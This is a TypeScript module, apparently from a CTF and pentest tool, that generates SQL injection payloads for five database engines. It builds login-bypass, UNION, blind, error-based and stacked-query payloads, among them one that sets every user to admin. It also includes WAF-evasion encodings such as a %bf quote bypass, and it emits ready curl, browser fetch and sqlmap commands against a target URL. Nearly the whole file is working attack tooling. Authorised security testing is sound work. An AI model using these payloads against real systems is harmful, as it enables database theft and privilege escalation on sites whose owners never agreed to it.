/**
 * SQL injection payload and command data for the generator/cheatsheet. Pure and offline: it only
 * builds strings to paste against a target you are allowed to test — Find The Flag never sends a
 * request anywhere. All of the DBMS-specific syntax, the technique templates, the WAF transforms
 * and the fetch/curl/sqlmap command builders live here, so they can be unit-tested without the UI.
 */

import { shellQuote as shq } from './_request-forge';

export type Dbms = 'mysql' | 'postgresql' | 'mssql' | 'sqlite' | 'oracle';
export type Technique =
  'auth-bypass' | 'union' | 'boolean-blind' | 'time-blind' | 'error-based' | 'stacked';
export type Method = 'GET' | 'POST';
/** Line-comment / space handling for simple WAF evasion. */
export type CommentStyle = '--' | '#' | '/**/';

export interface Waf {
  /** How to terminate / rewrite whitespace. */
  comment: CommentStyle;
  /** URL-encode the payload in the URL / body. */
  urlEncode: boolean;
  /** Randomise keyword case deterministically (SeLeCt). */
  randomCase: boolean;
  /** Prefix the quote with %bf (GBK multibyte quote-escape bypass). */
  bfPrefix: boolean;
}

export const DBMS_LABELS: Record<Dbms, string> = {
  mysql: 'MySQL / MariaDB',
  postgresql: 'PostgreSQL',
  mssql: 'Microsoft SQL Server',
  sqlite: 'SQLite',
  oracle: 'Oracle',
};

export const TECHNIQUE_LABELS: Record<Technique, string> = {
  'auth-bypass': 'Authentication bypass',
  union: 'UNION-based extraction',
  'boolean-blind': 'Boolean-blind',
  'time-blind': 'Time-blind',
  'error-based': 'Error-based',
  stacked: 'Stacked queries',
};

interface DbmsInfo {
  /** Function returning the server version. */
  version: string;
  /** Substring(str, pos, len) in this dialect. */
  substr: (s: string, pos: number, len: number) => string;
  /** Sleep for `n` seconds (cheatsheet form). */
  sleep: (n: number) => string;
  /** Sleep only when `cond` is true (cheatsheet form). */
  timeIf: (cond: string, n: number) => string;
  /**
   * The same two as what follows the closing quote of an injected string: a WHERE condition
   * where the engine has a sleep usable in an expression, a second statement otherwise.
   */
  sleepTail: (n: number) => string;
  timeIfTail: (cond: string, n: number) => string;
  /** List databases / schemas. */
  listDbs: string;
  /** List tables of the current database. */
  listTables: string;
  /** One table name of the current database, as a scalar sub-select body. */
  firstTable: string;
  /** What a SELECT without a table needs (Oracle). */
  dummyFrom: string;
  /** UNION columns must have matching types: a text leak only fits a text column. */
  strictUnion: boolean;
  /** A plausible first character of the version string, for the guess payloads. */
  versionStart: string;
  /** List columns of table T (as a literal 'T'). */
  listColumns: (table: string) => string;
  /** Error-based leak of `sub` (a scalar sub-select) into an error message, or null if n/a. */
  errorLeak: ((sub: string) => string) | null;
  /** The classic UNION tail: NULLs plus one column carrying the version. */
  unionVersionCol: string;
  /** `true` when `;`-separated stacked queries usually run. */
  stacked: 'yes' | 'no' | 'driver';
  /** Note on sleep support for time-blind. */
  sleepNote?: string;
}

const DB: Record<Dbms, DbmsInfo> = {
  mysql: {
    version: '@@version',
    substr: (s, p, l) => `SUBSTRING(${s},${p},${l})`,
    sleep: (n) => `SLEEP(${n})`,
    timeIf: (c, n) => `IF(${c},SLEEP(${n}),0)`,
    sleepTail: (n) => `AND SLEEP(${n})`,
    timeIfTail: (c, n) => `AND IF(${c},SLEEP(${n}),0)`,
    listDbs: 'SELECT schema_name FROM information_schema.schemata',
    listTables: 'SELECT table_name FROM information_schema.tables WHERE table_schema=database()',
    firstTable:
      'SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 1',
    dummyFrom: '',
    strictUnion: false,
    versionStart: '8',
    listColumns: (t) =>
      `SELECT column_name FROM information_schema.columns WHERE table_schema=database() AND table_name='${t}'`,
    errorLeak: (s) => `AND extractvalue(1,concat(0x7e,(${s})))`,
    unionVersionCol: '@@version',
    stacked: 'no',
  },
  postgresql: {
    version: 'version()',
    substr: (s, p, l) => `SUBSTR(${s},${p},${l})`,
    sleep: (n) => `pg_sleep(${n})`,
    timeIf: (c, n) => `CASE WHEN ${c} THEN pg_sleep(${n}) ELSE pg_sleep(0) END`,
    // pg_sleep() returns void, which is not a condition: select a constant from it instead.
    sleepTail: (n) => `AND 1=(SELECT 1 FROM pg_sleep(${n}))`,
    timeIfTail: (c, n) => `AND 1=(SELECT 1 FROM pg_sleep(CASE WHEN ${c} THEN ${n} ELSE 0 END))`,
    listDbs: 'SELECT datname FROM pg_database',
    listTables: "SELECT table_name FROM information_schema.tables WHERE table_schema='public'",
    firstTable:
      "SELECT table_name FROM information_schema.tables WHERE table_schema='public' LIMIT 1",
    dummyFrom: '',
    strictUnion: true,
    versionStart: 'P',
    listColumns: (t) =>
      `SELECT column_name FROM information_schema.columns WHERE table_name='${t}'`,
    errorLeak: (s) => `AND 1=CAST((${s}) AS int)`,
    unionVersionCol: 'version()',
    stacked: 'yes',
  },
  mssql: {
    version: '@@version',
    substr: (s, p, l) => `SUBSTRING(${s},${p},${l})`,
    sleep: (n) => `WAITFOR DELAY '0:0:${n}'`,
    timeIf: (c, n) => `IF(${c}) WAITFOR DELAY '0:0:${n}'`,
    // WAITFOR is a statement, never part of an expression: it runs as a second statement.
    sleepTail: (n) => `; WAITFOR DELAY '0:0:${n}'`,
    timeIfTail: (c, n) => `; IF(${c}) WAITFOR DELAY '0:0:${n}'`,
    listDbs: 'SELECT name FROM master..sysdatabases',
    listTables: "SELECT name FROM sysobjects WHERE xtype='U'",
    firstTable: "SELECT TOP 1 name FROM sysobjects WHERE xtype='U'",
    dummyFrom: '',
    strictUnion: true,
    versionStart: 'M',
    listColumns: (t) => `SELECT name FROM syscolumns WHERE id=object_id('${t}')`,
    errorLeak: (s) => `AND 1=CONVERT(int,(${s}))`,
    unionVersionCol: '@@version',
    stacked: 'yes',
  },
  sqlite: {
    version: 'sqlite_version()',
    substr: (s, p, l) => `SUBSTR(${s},${p},${l})`,
    sleep: () => `randomblob(1000000000)`,
    timeIf: (c) => `CASE WHEN ${c} THEN randomblob(1000000000) ELSE 0 END`,
    sleepTail: () => `AND randomblob(1000000000)`,
    timeIfTail: (c) => `AND CASE WHEN ${c} THEN randomblob(1000000000) ELSE 0 END`,
    listDbs: "SELECT 'main' /* SQLite: one database file */",
    listTables: "SELECT name FROM sqlite_master WHERE type='table'",
    firstTable: "SELECT name FROM sqlite_master WHERE type='table' LIMIT 1",
    dummyFrom: '',
    strictUnion: false,
    versionStart: '3',
    listColumns: (t) => `SELECT sql FROM sqlite_master WHERE type='table' AND name='${t}'`,
    errorLeak: null,
    unionVersionCol: 'sqlite_version()',
    stacked: 'driver',
    sleepNote: 'SQLite has no SLEEP(); time-blind leans on a heavy randomblob() operation.',
  },
  oracle: {
    version: 'banner FROM v$version WHERE rownum=1',
    substr: (s, p, l) => `SUBSTR(${s},${p},${l})`,
    sleep: (n) => `dbms_pipe.receive_message(('a'),${n})`,
    timeIf: (c, n) => `CASE WHEN ${c} THEN dbms_pipe.receive_message(('a'),${n}) ELSE 0 END`,
    // receive_message returns a number (1 on timeout), so it has to be compared.
    sleepTail: (n) => `AND 1=dbms_pipe.receive_message(('a'),${n})`,
    timeIfTail: (c, n) =>
      `AND 1=(CASE WHEN ${c} THEN dbms_pipe.receive_message(('a'),${n}) ELSE 0 END)`,
    listDbs: 'SELECT DISTINCT owner FROM all_tables',
    listTables: 'SELECT table_name FROM all_tables',
    // user_tables: the first row of all_tables is a system table.
    firstTable: 'SELECT table_name FROM user_tables WHERE rownum=1',
    dummyFrom: ' FROM dual',
    strictUnion: true,
    versionStart: 'O',
    // Unquoted identifiers are stored in upper case.
    listColumns: (t) =>
      `SELECT column_name FROM all_tab_columns WHERE table_name='${t.toUpperCase()}'`,
    // The leaked name stops at the first character XML refuses in a name: hide the spaces.
    errorLeak: (s) =>
      `AND 1=(SELECT UPPER(XMLType(chr(60)||chr(58)||REPLACE((${s}),' ','_')||chr(62))) FROM dual)`,
    unionVersionCol: '(SELECT banner FROM v$version WHERE rownum=1)',
    stacked: 'no',
    sleepNote:
      'Oracle every SELECT needs FROM (use FROM dual); sleep via dbms_pipe.receive_message.',
  },
};

export const info = (d: Dbms): DbmsInfo => DB[d];

export interface Payload {
  label: string;
  value: string;
}

const nulls = (n: number, replaceAt?: { index: number; with: string }): string =>
  Array.from({ length: n }, (_, i) =>
    replaceAt && i === replaceAt.index ? replaceAt.with : 'NULL',
  ).join(',');

/** The raw injection payloads for a technique and DBMS (before any WAF transform). */
export function buildPayloads(tech: Technique, dbms: Dbms, columns = 3): Payload[] {
  const db = DB[dbms];
  const out: Payload[] = [];
  // An AND payload shows nothing (no row, no delay) unless the value before the quote matches a row.
  const REAL = '(replace 1 with a value that exists)';
  const C = ' COMMENT'; // placeholder for the trailing line comment, substituted by applyWaf

  switch (tech) {
    case 'auth-bypass': {
      out.push(
        { label: 'Classic OR true', value: `' OR '1'='1` },
        { label: 'Comment out the rest', value: `' OR 1=1${C}` },
        { label: 'Known username', value: `admin'${C}` },
        { label: 'Parenthesised context', value: `') OR ('1'='1` },
        { label: 'Numeric context', value: `1 OR 1=1${C}` },
      );
      break;
    }
    case 'union': {
      const n = Math.max(1, columns);
      const from = db.dummyFrom;
      out.push(
        { label: `Column count probe (${n})`, value: `' ORDER BY ${n}${C}` },
        { label: `UNION with ${n} NULLs`, value: `' UNION SELECT ${nulls(n)}${from}${C}` },
      );
      // Where types must match, only a text column can carry a leak: one payload per position.
      const positions = db.strictUnion ? Array.from({ length: n }, (_, i) => i) : [0];
      const leak = (what: string, expr: string) => {
        for (const index of positions) {
          out.push({
            label: positions.length > 1 ? `${what} (column ${index + 1})` : what,
            value: `' UNION SELECT ${nulls(n, { index, with: expr })}${from}${C}`,
          });
        }
      };
      leak('UNION leaking the version', db.unionVersionCol);
      leak('UNION leaking a table name', `(${db.firstTable})`);
      break;
    }
    case 'boolean-blind': {
      const char = db.substr(`(SELECT ${db.version})`, 1, 1);
      out.push(
        { label: `TRUE condition ${REAL}`, value: `1' AND 1=1${C}` },
        { label: `FALSE condition ${REAL}`, value: `1' AND 1=2${C}` },
        {
          label: `First version char = guess ${REAL}`,
          value: `1' AND ${char}='${db.versionStart}'${C}`,
        },
      );
      break;
    }
    case 'time-blind': {
      out.push(
        { label: `Unconditional sleep ${REAL}`, value: `1' ${db.sleepTail(5)}${C}` },
        {
          label: `Conditional sleep (true → delay) ${REAL}`,
          value: `1' ${db.timeIfTail('1=1', 5)}${C}`,
        },
        {
          label: `Leak one bit by timing ${REAL}`,
          value: `1' ${db.timeIfTail(`${db.substr(`(SELECT ${db.version})`, 1, 1)}='${db.versionStart}'`, 5)}${C}`,
        },
      );
      break;
    }
    case 'error-based': {
      if (!db.errorLeak) {
        out.push({
          label: `${DBMS_LABELS[dbms]}: no reliable error-based primitive`,
          value: `/* ${DBMS_LABELS[dbms]} rarely leaks via errors; use boolean- or time-blind. */`,
        });
        break;
      }
      out.push(
        {
          label: 'Leak the version in an error',
          value: `' ${db.errorLeak(`SELECT ${db.version}`)}${C}`,
        },
        {
          label: 'Leak the first table',
          value: `' ${db.errorLeak(db.firstTable)}${C}`,
        },
      );
      break;
    }
    case 'stacked': {
      const note =
        db.stacked === 'yes'
          ? ''
          : ` (stacked queries: ${db.stacked === 'no' ? 'usually NOT supported here' : 'driver-dependent'})`;
      out.push(
        { label: `Second statement${note}`, value: `'; ${db.listTables}${C}` },
        {
          label: `Write (authorised targets only)${note}`,
          value: `'; UPDATE users SET admin=1${C}`,
        },
      );
      break;
    }
  }
  return out;
}

// --------------------------------------------------------------------------- WAF transforms

const LITERAL_OR_KEYWORD =
  /='[^']*'|\b(SELECT|UNION|FROM|WHERE|AND|OR|ORDER|BY|NULL|SLEEP|CONVERT|CAST|CONCAT|SUBSTRING|SUBSTR|VERSION|UPDATE|DELETE|INSERT|TABLE|DATABASE)\b/gi;

/** Deterministic alternating case (no RNG): "SELECT" -> "SeLeCt". */
function altCase(s: string): string {
  let i = 0;
  return s.replace(/[a-zA-Z]/g, (ch) => (i++ % 2 === 0 ? ch.toLowerCase() : ch.toUpperCase()));
}

/** Apply the trailing comment token and the whitespace/case transforms to a raw payload. */
export function applyWaf(raw: string, waf: Waf): string {
  // Protect the comment terminator from the whitespace rewrite (a line comment needs real
  // whitespace after the dashes, so "-- " must never become "--/**/"). A private-use sentinel
  // stands in for the terminator during the transforms, then becomes the real comment.
  const SENTINEL = '';
  let s = raw.replace(/ COMMENT/g, SENTINEL);
  if (waf.randomCase) {
    // A literal after "=" is data ('table', 'USERS'): changing its case changes the query.
    s = s.replace(LITERAL_OR_KEYWORD, (m) => (m.startsWith('=') ? m : altCase(m)));
  }
  if (waf.comment === '/**/') {
    // space2comment: significant spaces in the body become inline comments.
    s = s.replace(/ /g, '/**/');
  }
  // Add the terminator last: "-- " with its required trailing space (no leading space when the
  // body spaces are gone), or "#" for MySQL.
  const term = waf.comment === '#' ? '#' : '-- ';
  return s.split(SENTINEL).join(waf.comment === '/**/' ? term : ` ${term}`);
}

/**
 * Encode a payload for a query string or a form body, honouring the %bf multibyte-quote bypass.
 * Without the URL-encode option, only what the transport itself would eat is encoded: a raw "#"
 * starts the fragment, "&" the next parameter, "+" and "%" change meaning, and a trailing space
 * (the one "-- " needs) is stripped from a URL.
 */
export function urlEncodePayload(payload: string, waf: Waf): string {
  let enc: string;
  if (waf.urlEncode || waf.bfPrefix) {
    // Encode quotes explicitly (encodeURIComponent leaves ' untouched) so %bf can precede them.
    enc = encodeURIComponent(payload).replace(/'/g, '%27');
  } else {
    enc = payload.replace(/[%&#+\s]/g, (c) => encodeURIComponent(c));
  }
  if (waf.bfPrefix) {
    // Prepend %bf before the first quote: the GBK lead byte swallows a backslash the WAF may add.
    enc = enc.replace('%27', '%bf%27');
    if (!enc.includes('%bf')) enc = `%bf${enc}`;
  }
  return enc;
}

// --------------------------------------------------------------------------- command builders

export interface Target {
  url: string;
  param: string;
  method: Method;
  /** Other params already in the request, as a raw query/body string (optional). */
  baseParams?: string;
}

const PLACEHOLDER_URL = 'https://target.example/vuln.php';

function fullUrl(t: Target, encoded: string): string {
  const base = t.baseParams ? `${t.baseParams}&` : '';
  const url = withoutParam(t.url, t.param);
  const sep = !url.includes('?') ? '?' : /[?&]$/.test(url) ? '' : '&';
  return `${url}${sep}${base}${t.param}=${encoded}`;
}

/** The URL as pasted, without its fragment and without the parameter about to be injected. */
function withoutParam(url: string, param: string): string {
  const [page = '', ...rest] = url.replace(/#.*$/s, '').split('?');
  const kept = rest
    .join('?')
    .split('&')
    .filter((p) => p !== '' && p.split('=')[0] !== param);
  return kept.length ? `${page}?${kept.join('&')}` : page;
}

/** A browser-console fetch() snippet that sends the payload (run it against your own target). */
export function fetchSnippet(t: Target, payload: string, waf: Waf): string {
  const url = t.url || PLACEHOLDER_URL;
  const enc = urlEncodePayload(payload, waf);
  if (t.method === 'GET') {
    const full = fullUrl({ ...t, url }, enc);
    return `fetch(${JSON.stringify(full)}, { credentials: "include" })\n  .then(r => r.text())\n  .then(t => console.log(t.length, t.slice(0, 2000)));`;
  }
  const body = `${t.baseParams ? `${t.baseParams}&` : ''}${t.param}=${enc}`;
  return `fetch(${JSON.stringify(url)}, {\n  method: "POST",\n  credentials: "include",\n  headers: { "Content-Type": "application/x-www-form-urlencoded" },\n  body: ${JSON.stringify(body)},\n}).then(r => r.text()).then(t => console.log(t.length, t.slice(0, 2000)));`;
}

/** A curl command that sends the payload. */
export function curlCommand(t: Target, payload: string, waf: Waf): string {
  const url = t.url || PLACEHOLDER_URL;
  // --data-urlencode cannot carry the lone %bf byte: that payload goes in already encoded.
  const data = waf.bfPrefix
    ? `--data ${shq(`${t.param}=${urlEncodePayload(payload, waf)}`)}`
    : `--data-urlencode ${shq(`${t.param}=${payload}`)}`;
  const base = t.baseParams ? ` --data ${shq(t.baseParams)}` : '';
  return t.method === 'GET'
    ? `curl -s -G ${shq(withoutParam(url, t.param))}${base} ${data}`
    : `curl -s ${shq(url)}${base} ${data}`;
}

/** The matching sqlmap command for the target + technique + WAF options. */
export function sqlmapCommand(t: Target, tech: Technique, dbms: Dbms, waf: Waf): string {
  const url = t.url || PLACEHOLDER_URL;
  const techFlag: Record<Technique, string> = {
    'auth-bypass': 'BEU',
    union: 'U',
    'boolean-blind': 'B',
    'time-blind': 'T',
    'error-based': 'E',
    stacked: 'S',
  };
  const parts = [`sqlmap -u ${shq(t.method === 'GET' ? fullUrl({ ...t, url }, '1') : url)}`];
  if (t.method === 'POST') {
    parts.push(`--data ${shq(`${t.baseParams ? `${t.baseParams}&` : ''}${t.param}=1`)}`);
  }
  parts.push(`-p ${shq(t.param)}`);
  parts.push(`--dbms=${sqlmapDbms(dbms)}`);
  parts.push(`--technique=${techFlag[tech]}`);
  const tampers = sqlmapTampers(waf);
  if (tampers) parts.push(`--tamper=${tampers}`);
  parts.push('--batch', '--banner');
  return parts.join(' ');
}

function sqlmapDbms(d: Dbms): string {
  // MSSQL: sqlmap's own alias, with no space for the shell to split on.
  return {
    mysql: 'MySQL',
    postgresql: 'PostgreSQL',
    mssql: 'MSSQL',
    sqlite: 'SQLite',
    oracle: 'Oracle',
  }[d];
}

function sqlmapTampers(waf: Waf): string {
  const t: string[] = [];
  if (waf.comment === '/**/') t.push('space2comment');
  if (waf.randomCase) t.push('randomcase');
  if (waf.urlEncode || waf.bfPrefix) t.push('charencode');
  if (waf.bfPrefix) t.push('unmagicquotes');
  return t.join(',');
}

// --------------------------------------------------------------------------- cheatsheet

export interface CheatRow {
  dbms: Dbms;
  technique: Technique;
  goal: string;
  snippet: string;
}

/** The cheatsheet rows for a DBMS: the common extraction/evasion queries, ready to copy. */
export function cheatsheet(dbms: Dbms): CheatRow[] {
  const db = DB[dbms];
  const row = (technique: Technique, goal: string, snippet: string): CheatRow => ({
    dbms,
    technique,
    goal,
    snippet,
  });
  const rows: CheatRow[] = [
    row('auth-bypass', 'Login bypass', `' OR 1=1-- `),
    row('union', 'Server version', `SELECT ${db.version}`),
    row('union', 'List databases / schemas', db.listDbs),
    row('union', 'List tables', db.listTables),
    row('union', 'List columns of a table', db.listColumns('users')),
    row('boolean-blind', 'Nth char of a value', db.substr('(subquery)', 1, 1)),
    row('time-blind', 'Sleep 5s', db.sleep(5)),
    row('time-blind', 'Conditional delay', db.timeIf('1=1', 5)),
  ];
  if (db.errorLeak)
    rows.push(
      row('error-based', 'Leak a value via an error', db.errorLeak('SELECT ' + db.version)),
    );
  rows.push(
    row(
      'stacked',
      'Stacked query support',
      db.stacked === 'yes'
        ? 'Supported (use ;)'
        : db.stacked === 'no'
          ? 'Usually not supported'
          : 'Driver-dependent',
    ),
  );
  return rows;
}

/** Comment syntaxes accepted by a DBMS. */
export function commentSyntax(dbms: Dbms): string {
  const common = '-- comment (two dashes + space) · /* inline */';
  return dbms === 'mysql' ? `${common} · # comment` : common;
}

// --------------------------------------------------------------------------- "paste a context" heuristics

export interface ContextGuess {
  dbms: Dbms | null;
  dbmsReason: string;
  method: Method;
  params: string[];
  techniques: Technique[];
}

const DBMS_ERROR_SIGNS: { dbms: Dbms; re: RegExp }[] = [
  {
    dbms: 'mysql',
    re: /you have an error in your sql syntax|mysql_fetch|mariadb|MySQLSyntaxError/i,
  },
  {
    dbms: 'postgresql',
    re: /postgresql|pg_query|PG::|unterminated quoted string|syntax error at or near/i,
  },
  {
    dbms: 'mssql',
    re: /microsoft sql server|odbc sql server|unclosed quotation mark|incorrect syntax near/i,
  },
  { dbms: 'oracle', re: /ORA-\d{5}|oracle error|quoted string not properly terminated/i },
  { dbms: 'sqlite', re: /sqlite3?\.|sqlite[ _]error|unrecognized token|near ".*": syntax error/i },
];

/** Infer the probable DBMS, method, parameter names and useful techniques from pasted text. */
export function guessContext(text: string): ContextGuess {
  let dbms: Dbms | null = null;
  let dbmsReason =
    'no DBMS error signature found; try MySQL first, then confirm with the version query';
  for (const s of DBMS_ERROR_SIGNS) {
    if (s.re.test(text)) {
      dbms = s.dbms;
      dbmsReason = `matched a ${DBMS_LABELS[s.dbms]} error signature in the pasted text`;
      break;
    }
  }
  const method: Method = /method\s*=\s*["']?post|^\s*POST\s+\S/im.test(text) ? 'POST' : 'GET';
  const params = [
    ...text.matchAll(/<(?:input|select|textarea|button)\b[^<>]*?\sname\s*=\s*["']?([^"'\s>]+)/gi),
  ].map((m) => m[1]!);
  // Query strings: a bare URL, a form action, the request line of a pasted request.
  for (const [query] of text.matchAll(/\?[^\s"'<>#]+/g)) {
    for (const m of query.replace(/&amp;/g, '&').matchAll(/[?&]([^=&?]+)=/g)) params.push(m[1]!);
  }
  // The urlencoded body of a pasted request: a line that is nothing but a=b&c=d.
  if (method === 'POST') {
    for (const [body] of text.matchAll(/^[\w.[\]%-]+=[^\s&<>]*(?:&[\w.[\]%-]+=[^\s&<>]*)*\s*$/gm)) {
      for (const pair of body.split('&')) params.push(pair.split('=')[0]!);
    }
  }
  // Reasonable default techniques to try, most reliable first.
  const techniques: Technique[] = ['auth-bypass', 'union', 'boolean-blind', 'time-blind'];
  return { dbms, dbmsReason, method, params: [...new Set(params)], techniques };
}
